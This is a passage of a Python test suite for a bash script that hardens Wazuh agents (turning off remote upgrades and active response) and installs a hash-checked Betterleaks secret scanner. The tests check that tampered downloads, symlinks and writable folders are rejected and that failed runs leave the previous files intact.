        return subprocess.run(["bash", "-c", f'source "$1"; {pre} kiz_refuse_remote_upgrades "$2"', "-",
                               str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.conf)],
                              capture_output=True, text=True, env={"PATH": os.environ["PATH"]},
                              stdin=subprocess.DEVNULL, timeout=30)

    def upgrade_settings(self):
        import xml.etree.ElementTree as ET
        root = ET.fromstring("<r>" + re.sub(r"<!--.*?-->", "", self.conf.read_text(), flags=re.S) + "</r>")
        return root.findall("./ossec_config/agent-upgrade")

    def test_the_agent_refuses_remote_upgrades(self):
        r = self.refuse()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue(self.conf.read_text().startswith(self.CONF))          # the rest of the file is kept
        [mine] = self.upgrade_settings()
        self.assertEqual(mine.findtext("enabled"), "no")

    def test_running_it_again_leaves_one_block_with_the_same_mode(self):
        for _ in range(3):
            self.assertEqual(self.refuse().returncode, 0)
        self.assertEqual(self.conf.read_text().count("kiz-no-remote-upgrade: begin"), 1)
        self.assertEqual(self.conf.stat().st_mode & 0o777, 0o660)
        self.assertEqual([x.name for x in Path(self.tmp.name).iterdir()], ["ossec.conf"])

    def test_a_failure_halfway_keeps_the_old_file(self):
        r = self.refuse(pre="mv() { return 1; };")
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(self.conf.read_text(), self.CONF)
        self.assertEqual([x.name for x in Path(self.tmp.name).iterdir()], ["ossec.conf"])

    def test_every_agent_gets_it_before_it_restarts(self):
        script = (REPO / "scripts" / "wazuh-agent-setup.sh").read_text()
        call = script.index('kiz_refuse_remote_upgrades "$conf"')
        self.assertLess(call, script.index("systemctl restart wazuh-agent"))
        self.assertNotIn("if", script[script.rindex("\n", 0, call):call])   # not only on kiz server


class WazuhAgentRefusesRemoteCommandsTest(unittest.TestCase):
    """Wazuh's package leaves active response on: whoever controls the manager can then run its scripts as root here."""

    # as Wazuh's package writes it (v4.14.10, src/init/inst-functions.sh)
    CONF = ("<!-- Wazuh - Agent -->\n<ossec_config>\n  <client>\n  </client>\n\n  <!-- Active response -->\n  <active-response>\n"
            "    <disabled>no</disabled>\n    <ca_store>etc/wpk_root.pem</ca_store>\n  </active-response>\n</ossec_config>\n")

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.conf = Path(self.tmp.name) / "ossec.conf"
        self.conf.write_text(self.CONF)
        self.conf.chmod(0o660)

    def refuse(self, pre=""):
        return subprocess.run(["bash", "-c", f'source "$1"; {pre} kiz_refuse_remote_commands "$2"', "-",
                               str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.conf)],
                              capture_output=True, text=True, env={"PATH": os.environ["PATH"]},
                              stdin=subprocess.DEVNULL, timeout=30)

    def test_the_first_value_wazuh_reads_is_off(self):
        # Wazuh's execd takes the first <active-response><disabled> of the file (OS_GetOneContentforElement)
        import xml.etree.ElementTree as ET
        r = self.refuse()
        self.assertEqual(r.returncode, 0, r.stderr)
        root = ET.fromstring("<r>" + re.sub(r"<!--.*?-->", "", self.conf.read_text(), flags=re.S) + "</r>")
        self.assertEqual([x.text for x in root.findall("./ossec_config/active-response/disabled")], ["yes", "no"])
        self.assertTrue(self.conf.read_text().endswith(self.CONF))            # the rest of the file is kept

    def test_running_it_again_leaves_one_block_with_the_same_mode(self):
        for _ in range(3):
            self.assertEqual(self.refuse().returncode, 0)
        self.assertEqual(self.conf.read_text().count("kiz-no-active-response: begin"), 1)
        self.assertTrue(self.conf.read_text().endswith(self.CONF))
        self.assertEqual(self.conf.stat().st_mode & 0o777, 0o660)
        self.assertEqual([x.name for x in Path(self.tmp.name).iterdir()], ["ossec.conf"])

    def test_a_failure_halfway_keeps_the_old_file(self):
        self.assertNotEqual(self.refuse(pre="mv() { return 1; };").returncode, 0)
        self.assertEqual(self.conf.read_text(), self.CONF)
        self.assertEqual([x.name for x in Path(self.tmp.name).iterdir()], ["ossec.conf"])

    def test_every_agent_gets_it_before_it_restarts(self):
        script = (REPO / "scripts" / "wazuh-agent-setup.sh").read_text()
        call = script.index('kiz_refuse_remote_commands "$conf"')
        self.assertLess(call, script.index("systemctl restart wazuh-agent"))
        self.assertNotIn("if", script[script.rindex("\n", 0, call):call])


class WazuhKizAgentTest(unittest.TestCase):
    """scripts/wazuh-agent-setup.sh puts the kiz agent and Betterleaks (from github.com, checked by its hash) on the server and has the
    Wazuh agent run it: once a day at the server's own time between 01:00 and 05:00 (docs/decisions.md, 14.) and when
    the agent starts. What it prints reaches kiz server as the wodle's lines (compose/wazuh-manager/kiz_rules.xml)."""

    CONF = WazuhAgentWatchKizTest.CONF

    def setUp(self):
        self.tmp = tempfile.TemporaryDirectory()
        self.addCleanup(self.tmp.cleanup)
        self.root = Path(self.tmp.name) / "root"
        (self.root / "var/ossec/etc").mkdir(parents=True)
        self.root.chmod(0o755)
        self.conf = self.root / "var/ossec/etc/ossec.conf"
        self.conf.write_text(self.CONF)
        self.fake_tools()

    def setup_agent(self, name="app01", pre="", **env):
        """The part of the line that puts the kiz agent on the server, with what the line carries (env). github.com
        is a stand-in curl that serves self.tarball; uname -m says $FAKE_ARCH (x86_64 unless a test says)."""
        e = {"PATH": f"{self.bin}:{os.environ['PATH']}", "KIZ_OWNER_UID": str(os.getuid()), "TMPDIR": str(self.tmpdir),
             **self.line_env(), **env}
        e = {k: v for k, v in e.items() if v is not None}
        # one statement each under set -e, as kiz_wazuh_setup runs them (after && a failure inside would not stop)
        # the set is made beside the one Wazuh runs, the wodle names it (the switch), then the others go
        return subprocess.run(["bash", "-c", f'set -e; source "$1"; {pre} kiz_agent_check_folders "$2"; set="$(kiz_agent_install "$2")"; '
                               'kiz_agent_wodle "$3" "$4" "$2" "$set"; kiz_agent_sets_clean "$2" "$set"', "-",
                               str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.root), str(self.conf), name],
                              capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=60, env=e)

    def make_tarball(self, name, members):
        """A release asset like Betterleaks': a tar.gz with the program `betterleaks` (and LICENSE, README.md)."""
        import io
        path = Path(self.tmp.name) / name
        with tarfile.open(path, "w:gz") as tar:
            for member, data, mode in members:
                info = tarfile.TarInfo(member)
                if isinstance(data, Path):   # a link
                    info.type, info.linkname = tarfile.SYMTYPE, str(data)
                    tar.addfile(info)
                    continue
                info.size, info.mode = len(data), mode
                tar.addfile(info, io.BytesIO(data))
        return path

    def line_env(self):
        import base64, gzip, hashlib
        gz = lambda b: base64.b64encode(gzip.compress(b, 9, mtime=0)).decode()
        return {"BETTERLEAKS_VERSION": "1.9.0",
                "BETTERLEAKS_SHA256_LINUX_X64": hashlib.sha256(self.tarball.read_bytes()).hexdigest(),
                "BETTERLEAKS_SHA256_LINUX_ARM64": hashlib.sha256(self.tarball_arm.read_bytes()).hexdigest(),
                "KIZ_AGENT_GZ": gz((REPO / "scripts" / "kiz-agent").read_bytes()),
                "KIZ_BL_CONFIG_GZ": gz((REPO / "config" / "betterleaks.toml").read_bytes())}

    def fake_tools(self):
        from .test_kiz_agent import FAKE_BETTERLEAKS
        self.bin = Path(self.tmp.name) / "bin"
        self.bin.mkdir()
        self.tmpdir = Path(self.tmp.name) / "tmp"
        self.tmpdir.mkdir()
        self.program = FAKE_BETTERLEAKS.encode()
        files = [("LICENSE", b"MIT\n", 0o644), ("README.md", b"x\n", 0o644)]
        self.tarball = self.make_tarball("x64.tar.gz", files + [("betterleaks", self.program, 0o755)])
        self.tarball_arm = self.make_tarball("arm64.tar.gz", files + [("betterleaks", self.program + b"#arm\n", 0o755)])
        # curl -fsSL ... -o <file> <url>: logs the URL; serves the asset of that architecture, or fails (FAKE_CURL=fail)
        (self.bin / "curl").write_text(
            '#!/usr/bin/env bash\n'
            f'printf "%s\\n" "$*" >> {self.tmp.name}/curl.args\n'
            'out=""; url=""\n'
            'while (( $# )); do case "$1" in -o) out="$2"; shift 2 ;; http*) url="$1"; shift ;; *) shift ;; esac; done\n'
            f'echo "$url" >> {self.tmp.name}/curl.log\n'
            '[[ "${FAKE_CURL:-}" == fail ]] && exit 7\n'
            '[[ "${FAKE_CURL:-}" == hang ]] && exit 28\n'
            '[[ "${FAKE_CURL:-}" == full ]] && { head -c 100 /dev/zero > "$out"; exit 23; }\n'
            f'case "$url" in *arm64*) cp {self.tarball_arm} "$out" ;; *) cp "${{FAKE_TARBALL:-{self.tarball}}}" "$out" ;; esac\n')
        (self.bin / "uname").write_text('#!/usr/bin/env bash\n[[ "$1" == -m ]] && { echo "${FAKE_ARCH:-x86_64}"; exit 0; }\n'
                                        f'exec {shutil.which("uname")} "$@"\n')
        for f in ("curl", "uname"):
            (self.bin / f).chmod(0o755)

    def files(self) -> dict:
        """Everything kiz put in /opt/kiz-agent (every set) and ossec.conf: what a failed run must leave as it was."""
        d = self.root / "opt/kiz-agent"
        out = {str(p.relative_to(d)): p.read_bytes() for p in d.rglob("*") if p.is_file()} if d.exists() else {}
        out["ossec.conf"] = self.conf.read_bytes()
        return out

    def set_dir(self) -> Path:
        """The folder of the kiz agent Wazuh runs: the wodle's command's"""
        return self.root / self.wodle()["command"].lstrip("/").rsplit("/", 1)[0]

    def curl_calls(self):
        log = Path(self.tmp.name) / "curl.log"
        return log.read_text().splitlines() if log.exists() else []

    def run_installed(self, apps=None):
        """The installed kiz agent, run as the Wazuh agent runs it, on this test's folders (R): only what needs root
        (the namespaces, the app owner's uid) is replaced. Its done line and its secrets lines."""
        for path, files in (apps or {}).items():
            for name, text in files.items():
                f = self.root / path / name
                f.parent.mkdir(parents=True, exist_ok=True)
                f.write_text(text)
        self.assertEqual((self.root / "var/lib/kiz-agent").stat().st_mode & 0o777, 0o700)
        script = ('source "$1"; R="$2"\n'
                  'kiz_isolate() { local secs="$1"; shift 3; timeout -s KILL "$secs" env -i PATH="$PATH" "$@"; }\n'
                  'kiz_agent_main')
        r = subprocess.run(["bash", "-c", script, "-", str(self.set_dir() / "kiz-agent"), str(self.root)],
                           capture_output=True, text=True, stdin=subprocess.DEVNULL, timeout=120,
                           env={"PATH": os.environ["PATH"]})
        self.assertEqual(r.stderr, "")
        lines = [json.loads(x) for x in r.stdout.splitlines()]
        [done] = [x for x in lines if x["type"] == "done"]
        return done, [x for x in lines if x["type"] == "secrets"]

    def wodle(self):
        import xml.etree.ElementTree as ET
        root = ET.fromstring("<r>" + re.sub(r"<!--.*?-->", "", self.conf.read_text(), flags=re.S) + "</r>")
        [w] = [w for w in root.findall("./ossec_config/wodle") if w.get("name") == "command"]
        return {c.tag: c.text for c in w}

    def test_the_agent_and_the_wodle_that_runs_it_checked_by_its_hash(self):
        import hashlib
        r = self.setup_agent()
        self.assertEqual(r.returncode, 0, r.stderr)
        agent = self.set_dir() / "kiz-agent"
        self.assertEqual(agent.stat().st_mode & 0o777, 0o755)
        self.assertEqual(agent.parent.stat().st_mode & 0o777, 0o755)   # the app's owner runs Betterleaks from it
        self.assertEqual((self.root / "var/lib/kiz-agent").stat().st_mode & 0o777, 0o700)
        w = self.wodle()
        self.assertEqual(w["tag"], "kiz-agent")
        self.assertRegex(w["command"], r"^/opt/kiz-agent/sets/[A-Za-z0-9.]+/kiz-agent$")
        self.assertEqual(w["verify_sha256"], hashlib.sha256(agent.read_bytes()).hexdigest())
        self.assertEqual((w["interval"], w["run_on_start"], w["timeout"], w["ignore_output"], w["disabled"]),
                         ("1d", "yes", "1800", "no", "no"))
        self.assertTrue(self.conf.read_text().startswith(self.CONF))

    def test_each_server_its_own_time_between_one_and_five(self):
        times = set()
        for name in ("app01", "app02", "web01", "worker01", "kiz-server"):
            self.conf.write_text(self.CONF)
            self.assertEqual(self.setup_agent(name).returncode, 0)
            t = self.wodle()["time"]
            self.assertRegex(t, r"^0[1-4]:[0-5][0-9]$")
            self.assertEqual(self.setup_agent(name).returncode, 0)
            self.assertEqual(self.wodle()["time"], t)                      # the same server, the same time
            times.add(t)
        self.assertGreater(len(times), 1)

    def test_running_the_line_again_on_a_connected_server_leaves_one_block_and_kizs_other_blocks(self):
        self.conf.write_text(self.CONF + "<!-- kiz-no-remote-upgrade: begin -->\n<ossec_config>\n</ossec_config>\n"
                             "<!-- kiz-no-remote-upgrade: end -->\n")
        for _ in range(3):
            self.assertEqual(self.setup_agent().returncode, 0)
        text = self.conf.read_text()
        self.assertEqual(text.count("kiz-agent: begin"), 1)
        self.assertEqual(text.count("kiz-no-remote-upgrade: begin"), 1)

    def test_a_folder_others_can_write_stops_it_before_anything_is_written(self):
        # whoever can replace the folder runs code as root: the hash is checked before the run, not during it
        (self.root / "opt").mkdir()
        (self.root / "opt").chmod(0o2775)
        r = self.setup_agent()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn(f"{self.root}/opt", r.stderr)
        self.assertIn("2775", r.stderr)
        self.assertIn("chmod go-w", r.stderr)
        self.assertFalse((self.root / "opt/kiz-agent").exists())
        self.assertEqual(self.conf.read_text(), self.CONF)

    def test_a_folder_of_another_owner_or_a_link_stops_it(self):
        other = Path(self.tmp.name) / "elsewhere"
        other.mkdir()
        (self.root / "opt").mkdir()
        (self.root / "opt/kiz-agent").symlink_to(other)
        r = self.setup_agent()
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("link", r.stderr)
        self.assertEqual(list(other.iterdir()), [])
        (self.root / "opt/kiz-agent").unlink()
        # an owner other than the one of the test's folders (root runs the tests on some machines)
        r = subprocess.run(["bash", "-c", 'source "$1"; kiz_agent_check_folders "$2"', "-",
                            str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.root)],
                           capture_output=True, text=True,
                           env={"PATH": os.environ["PATH"], "KIZ_OWNER_UID": str(os.getuid() + 1)})
        self.assertNotEqual(r.returncode, 0)                   # the test's folders are not that owner's
        self.assertIn("not root", r.stderr)
        self.assertIn("chown root", r.stderr)

    TEMPLATE = ("{{ range . }}F\t{{ .RuleID }}\t{{ .StartLine }}\t{{ base64Encode .File }}\t{{ base64Encode .Secret }}\n"
                "{{ end }}")

    def test_the_line_installs_betterleaks_from_github_checked_by_its_hash_and_the_agent_finds_values(self):
        import hashlib
        r = self.setup_agent()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.curl_calls(), [
            "https://github.com/betterleaks/betterleaks/releases/download/v1.9.0/betterleaks_1.9.0_linux_x64.tar.gz"])
        d = self.set_dir()
        self.assertEqual((d / "betterleaks").read_bytes(), self.program)
        self.assertEqual((d / "betterleaks.toml").read_text(), (REPO / "config/betterleaks.toml").read_text())
        # Betterleaks v1.9.0: b64enc works but warns that it is deprecated; base64Encode does not
        self.assertEqual((d / "report.tmpl").read_text(), self.TEMPLATE)
        modes = {f: (d / f).stat().st_mode & 0o777 for f in ("betterleaks", "betterleaks.toml", "report.tmpl", "skip", "kiz-agent")}
        self.assertEqual(modes, {"betterleaks": 0o755, "betterleaks.toml": 0o644, "report.tmpl": 0o644, "skip": 0o644,
                                 "kiz-agent": 0o755})
        self.assertEqual(sorted(p.name for p in d.iterdir() if p.name.startswith(".")), [])   # no temporary file left
        self.assertEqual([p.name for p in (self.root / "opt/kiz-agent").iterdir()], ["sets"])
        self.assertEqual([p for p in (self.root / "opt/kiz-agent/sets").iterdir()], [d])   # the one set
        self.assertEqual(list(self.tmpdir.iterdir()), [])
        self.assertEqual((d / "skip").read_text(), "")                      # nothing skipped but .env
        # the agent is the one in the repository, with the hashes of what it runs filled in
        agent = (d / "kiz-agent").read_text()
        sums = {name: hashlib.sha256((d / name).read_bytes()).hexdigest()
                for name in ("betterleaks", "betterleaks.toml", "report.tmpl", "skip")}
        filled = "KIZ_SUMS='" + "".join(f"{h}  {n}\n" for n, h in sums.items()).rstrip("\n") + "'"
        self.assertEqual(agent, (REPO / "scripts/kiz-agent").read_text().replace("KIZ_SUMS=''", filled, 1))
        self.assertEqual(self.wodle()["verify_sha256"], hashlib.sha256(agent.encode()).hexdigest())
        # and it runs: Betterleaks is there and matches its hash, a value in an app is found
        done, secrets = self.run_installed({"srv/shop": {"Gemfile.lock": "x", "app.rb": "SECRET=ghp_x\n"}})
        self.assertEqual((done["status"], done["checked"]), ("ok", 1))
        [s] = secrets
        self.assertEqual(len(s["found"]), 1)

    def test_an_arm_server_gets_the_arm_program(self):
        r = self.setup_agent(FAKE_ARCH="aarch64")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.curl_calls(), [
            "https://github.com/betterleaks/betterleaks/releases/download/v1.9.0/betterleaks_1.9.0_linux_arm64.tar.gz"])
        self.assertEqual((self.set_dir() / "betterleaks").read_bytes(), self.program + b"#arm\n")

    def test_running_the_line_again_keeps_the_program_without_github(self):
        self.assertEqual(self.setup_agent().returncode, 0)
        r = self.setup_agent(FAKE_CURL="fail")
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(self.curl_calls()), 1)                          # not downloaded again
        self.assertEqual((self.set_dir() / "betterleaks").read_bytes(), self.program)
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_new_betterleaks_version_downloads_again(self):
        self.assertEqual(self.setup_agent().returncode, 0)
        other = self.make_tarball("new.tar.gz", [("betterleaks", self.program + b"#new\n", 0o755)])
        import hashlib
        r = self.setup_agent(BETTERLEAKS_VERSION="1.9.1", FAKE_TARBALL=str(other),
                             BETTERLEAKS_SHA256_LINUX_X64=hashlib.sha256(other.read_bytes()).hexdigest())
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.curl_calls()[-1], "https://github.com/betterleaks/betterleaks/releases/download/v1.9.1/"
                                                "betterleaks_1.9.1_linux_x64.tar.gz")
        self.assertEqual((self.set_dir() / "betterleaks").read_bytes(), self.program + b"#new\n")
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def assert_installed_without_betterleaks(self, r, why):
        # the Wazuh agent and the kiz agent are installed all the same (decided 2026-11-18): the kiz agent says it
        # could not look, and kiz server shows that
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertIn(why, r.stderr)
        self.assertIn("Betterleaks", r.stderr)
        self.assertIn("run this line again", r.stderr)
        self.assertFalse((self.set_dir() / "betterleaks").exists())
        self.assertEqual(sorted(p.name for p in self.set_dir().iterdir()),
                         ["betterleaks.toml", "kiz-agent", "report.tmpl", "skip"])  # no download or temporary folder left
        self.assertEqual(list(self.tmpdir.iterdir()), [])
        self.assertEqual(self.run_installed({"srv/a": {"go.sum": "x"}})[0]["status"], "no_scanner")

    def test_github_out_of_reach_installs_the_rest_and_the_agent_says_it_has_no_scanner(self):
        self.assert_installed_without_betterleaks(self.setup_agent(FAKE_CURL="fail"), "github.com")

    def test_a_download_whose_hash_differs_is_not_installed(self):
        bad = self.make_tarball("bad.tar.gz", [("betterleaks", b"#!/bin/sh\necho evil\n", 0o755)])
        self.assert_installed_without_betterleaks(self.setup_agent(FAKE_TARBALL=str(bad)), "sha256")

    def test_an_upgrade_whose_betterleaks_cannot_be_had_keeps_the_whole_set_there_before(self):
        # decision 75.: kiz agent, its settings, verify_sha256 and Betterleaks are replaced together, or not at all
        import hashlib
        self.assertEqual(self.setup_agent().returncode, 0)
        before = {p.name: p.read_bytes() for p in self.set_dir().iterdir()}
        conf = self.conf.read_text()
        other = self.make_tarball("new.tar.gz", [("betterleaks", self.program + b"#new\n", 0o755)])
        r = self.setup_agent(BETTERLEAKS_VERSION="1.9.1", FAKE_CURL="fail",
                             BETTERLEAKS_SHA256_LINUX_X64=hashlib.sha256(other.read_bytes()).hexdigest())
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("kept the kiz agent that was there", r.stderr)
        self.assertEqual(self.conf.read_text(), conf)
        self.assertEqual({p.name: p.read_bytes() for p in self.set_dir().iterdir()}, before)
        self.assertEqual(len(list((self.root / "opt/kiz-agent/sets").iterdir())), 1)   # the new one did not stay
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_copy_of_the_betterleaks_there_that_fails_changes_nothing(self):
        # errexit is off in "$(...) || rc=$?": a cat that failed went on as "keep" (the review's round 1)
        self.assertEqual(self.setup_agent().returncode, 0)
        before = self.files()
        (self.bin / "cat").write_text('#!/bin/bash\n[[ "$1" == */sets/*/betterleaks ]] && { printf x; exit 1; }\n'
                                      'exec /usr/bin/cat "$@"\n')
        (self.bin / "cat").chmod(0o755)
        r = self.setup_agent(KIZ_SECRETS_SKIP="other.key")       # a new set, Betterleaks copied from the one there
        (self.bin / "cat").unlink()
        self.assertNotEqual(r.returncode, 0)
        self.assertEqual(self.files(), before)

    def test_another_run_s_cleanup_keeps_the_set_ossec_conf_names(self):
        # two scans at once: B switched after A, then A cleans up (the review's round 1; the lock is TODO.md's)
        self.assertEqual(self.setup_agent().returncode, 0)
        named = self.set_dir()
        e = {"PATH": f"{self.bin}:{os.environ['PATH']}", "KIZ_OWNER_UID": str(os.getuid()), "TMPDIR": str(self.tmpdir),
             **self.line_env(), "KIZ_SECRETS_SKIP": "other.key"}
        r = subprocess.run(["bash", "-c", 'set -e; source "$1"; a="$(kiz_agent_install "$2")"; kiz_agent_sets_clean "$2" "$a"',
                            "-", str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.root)],
                           capture_output=True, text=True, timeout=60, env=e)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertTrue((named / "kiz-agent").exists())
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_betterleaks_others_can_write_is_not_taken_into_a_new_set(self):
        # the round 2 review: the files of the set there are checked as its folders are
        self.assertEqual(self.setup_agent().returncode, 0)
        before = self.files()
        b = self.set_dir() / "betterleaks"
        b.chmod(0o775)
        r = self.setup_agent(KIZ_SECRETS_SKIP="other.key")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("can be written by its group", r.stderr)
        b.chmod(0o755)
        self.assertEqual(self.files(), before)

    def test_what_kiz_did_not_make_in_its_folder_stays(self):
        # the round 2 review: only kiz's sets and the files it made go
        self.assertEqual(self.setup_agent().returncode, 0)
        mine = self.root / "opt/kiz-agent/sets/backup-20261229"
        mine.mkdir()
        (mine / "x").write_text("x")
        self.assertEqual(self.setup_agent(KIZ_SECRETS_SKIP="other.key").returncode, 0)
        self.assertTrue((mine / "x").exists())

    def test_a_set_others_can_write_changes_nothing(self):
        self.assertEqual(self.setup_agent().returncode, 0)
        before = self.files()
        d = self.set_dir()
        d.chmod(0o775)
        self.addCleanup(lambda: d.exists() and d.chmod(0o755))
        r = self.setup_agent(KIZ_SECRETS_SKIP="other.key")
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("can be written by its group", r.stderr)
        self.assertEqual(self.files(), before)

    def test_a_new_set_made_but_not_switched_to_leaves_the_one_wazuh_runs_whole(self):
        # stopped after the new set was made, before the wodle named it (the next run removes the one left over)
        self.assertEqual(self.setup_agent().returncode, 0)
        before = {p.name: p.read_bytes() for p in self.set_dir().iterdir()}
        conf = self.conf.read_text()
        e = {"PATH": f"{self.bin}:{os.environ['PATH']}", "KIZ_OWNER_UID": str(os.getuid()), "TMPDIR": str(self.tmpdir),
             **self.line_env(), "KIZ_SECRETS_SKIP": "master.key"}
        r = subprocess.run(["bash", "-c", 'set -e; source "$1"; kiz_agent_install "$2"', "-",
                            str(REPO / "scripts" / "wazuh-agent-setup.sh"), str(self.root)],
                           capture_output=True, text=True, timeout=60, env=e)
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(self.conf.read_text(), conf)
        self.assertEqual({p.name: p.read_bytes() for p in self.set_dir().iterdir()}, before)
        self.assertEqual(self.run_installed()[0]["status"], "ok")
        self.assertEqual(self.setup_agent().returncode, 0)
        self.assertEqual(len(list((self.root / "opt/kiz-agent/sets").iterdir())), 1)

    def test_a_server_set_up_with_the_folder_of_before_gets_a_set_and_loses_the_old_files(self):
        # kiz agents installed before the sets: their files right in /opt/kiz-agent
        d = self.root / "opt/kiz-agent"
        d.mkdir(parents=True)
        for f in ("kiz-agent", "betterleaks", "betterleaks.sha256", "betterleaks.toml", "report.tmpl", "skip"):
            (d / f).write_text("old\n")
        self.assertEqual(self.setup_agent().returncode, 0)
        self.assertEqual(sorted(p.name for p in d.iterdir()), ["sets"])
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_program_changed_on_the_server_is_downloaded_again(self):
        self.assertEqual(self.setup_agent().returncode, 0)
        (self.set_dir() / "betterleaks").write_bytes(b"#!/bin/sh\nexit 0\n")
        self.assertEqual(self.setup_agent().returncode, 0)
        self.assertEqual(len(self.curl_calls()), 2)
        self.assertEqual((self.set_dir() / "betterleaks").read_bytes(), self.program)

    def test_a_link_in_the_download_is_not_installed(self):
        bad = self.make_tarball("link.tar.gz", [("betterleaks", Path("/bin/sh"), 0)])
        import hashlib
        self.assert_installed_without_betterleaks(
            self.setup_agent(FAKE_TARBALL=str(bad), BETTERLEAKS_SHA256_LINUX_X64=hashlib.sha256(bad.read_bytes()).hexdigest()),
            "betterleaks")

    def test_another_architecture_installs_the_rest(self):
        self.assert_installed_without_betterleaks(self.setup_agent(FAKE_ARCH="s390x"), "s390x")
        self.assertEqual(self.curl_calls(), [])

    def test_the_download_is_https_only_follows_githubs_redirect_and_gives_up_in_time(self):
        # release assets are redirects to another host (-L); an error page is no file (-f); a server with no route
        # must not keep the user waiting at the line
        self.assertEqual(self.setup_agent().returncode, 0)
        args = (Path(self.tmp.name) / "curl.args").read_text().split()
        self.assertTrue({"-fsSL", "--proto", "=https", "--connect-timeout", "--max-time"} <= set(args), args)
        self.assertLessEqual(int(args[args.index("--connect-timeout") + 1]), 30)
        # a new pin on a server whose Betterleaks works: kiz keeps the set there rather than drop Betterleaks
        r = self.setup_agent(FAKE_CURL="hang", BETTERLEAKS_SHA256_LINUX_X64="c" * 64)
        self.assertNotEqual(r.returncode, 0)
        self.assertIn("github.com", r.stderr)
        self.assertIn("kept the kiz agent that was there", r.stderr)

    def test_running_the_line_again_once_github_is_reached_installs_betterleaks(self):
        self.assert_installed_without_betterleaks(self.setup_agent(FAKE_CURL="fail"), "github.com")
        r = self.setup_agent()
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(self.curl_calls()), 2)
        self.assertEqual((self.set_dir() / "betterleaks").read_bytes(), self.program)
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_running_it_again_with_the_same_inputs_changes_nothing(self):
        self.assertEqual(self.setup_agent().returncode, 0)
        agent, conf = (self.set_dir() / "kiz-agent").read_text(), self.conf.read_text()
        self.assertEqual(self.setup_agent(FAKE_CURL="fail").returncode, 0)
        self.assertEqual((self.set_dir() / "kiz-agent").read_text(), agent)
        self.assertEqual(self.conf.read_text(), conf)

    def test_new_betterleaks_settings_without_a_new_version_are_installed_and_hashed(self):
        import base64, gzip, hashlib
        self.assertEqual(self.setup_agent().returncode, 0)
        toml = (REPO / "config/betterleaks.toml").read_bytes() + b"# changed\n"
        r = self.setup_agent(FAKE_CURL="fail", KIZ_BL_CONFIG_GZ=base64.b64encode(gzip.compress(toml)).decode())
        self.assertEqual(r.returncode, 0, r.stderr)
        self.assertEqual(len(self.curl_calls()), 1)
        self.assertEqual((self.set_dir() / "betterleaks.toml").read_bytes(), toml)
        agent = (self.set_dir() / "kiz-agent").read_bytes()
        self.assertIn(hashlib.sha256(toml).hexdigest().encode() + b"  betterleaks.toml", agent)
        self.assertEqual(self.wodle()["verify_sha256"], hashlib.sha256(agent).hexdigest())
        self.assertEqual(self.run_installed()[0]["status"], "ok")

    def test_a_server_with_the_stub_gets_the_agent_and_its_first_run_looks(self):
        # the stub (the line before this one) wrote the same "last run" file: the new agent, started by the line's
        # restart, would skip its first run as "at most once an hour" and look at nothing until the night
        import hashlib
        fixture = REPO / "kiz-core/tests/fixtures/stub-agent"   # made by the line of commit 1870ad0 (its README)
        (self.root / "opt/kiz-agent").mkdir(parents=True)
        (self.root / "var/lib/kiz-agent").mkdir(parents=True, mode=0o700)
        shutil.copy(fixture / "kiz-agent", self.root / "opt/kiz-agent/kiz-agent")
        (self.root / "opt/kiz-agent/kiz-agent").chmod(0o755)
        shutil.copy(fixture / "ossec.conf", self.conf)
        stub = (self.root / "opt/kiz-agent/kiz-agent").read_text().replace("/var/lib/kiz-agent", str(self.root / "var/lib/kiz-agent"))
        ran = subprocess.run(["bash", "-c", stub], capture_output=True, text=True, env={})
        self.assertEqual(json.loads(ran.stdout)["agent"], "stub-1")
        self.assertTrue((self.root / "var/lib/kiz-agent/last").exists())
        r = self.setup_agent()
        self.assertEqual(r.returncode, 0, r.stderr)
        agent = (self.set_dir() / "kiz-agent").read_bytes()
        self.assertEqual(self.wodle()["verify_sha256"], hashlib.sha256(agent).hexdigest())
        self.assertEqual(self.conf.read_text().count("kiz-agent: begin"), 1)
        self.assertEqual(sorted(p.name for p in (self.root / "opt/kiz-agent").iterdir()), ["sets"])   # the stub went
        done, secrets = self.run_installed({"srv/shop": {"Gemfile.lock": "x", "app.rb": "SECRET=ghp_x\n"}})
        self.assertNotIn("skipped", done)
        from kiz_core import scan_status
        self.assertEqual((done["agent"], done["status"], done["checked"]), (scan_status.KIZ_AGENT_VERSION, "ok", 1))

    def test_the_files_the_user_skips_go_to_betterleaks_and_the_agent(self):
        import tomllib, hashlib, re as re_
        r = self.setup_agent(KIZ_SECRETS_SKIP=".env.prd,master.key,app+1.cfg")
        self.assertEqual(r.returncode, 0, r.stderr)
        d = self.set_dir()
        self.assertEqual((d / "skip").read_text(), ".env.prd\nmaster.key\napp+1.cfg\n")
        toml = (d / "betterleaks.toml").read_text()
        self.assertTrue(toml.startswith((REPO / "config/betterleaks.toml").read_text()))
        paths = [p for a in tomllib.loads(toml)["allowlists"] for p in a["paths"]]
        added = [p for p in paths if p not in [q for a in tomllib.loads((REPO / "config/betterleaks.toml").read_text())["allowlists"]
                                                for q in a["paths"]]]
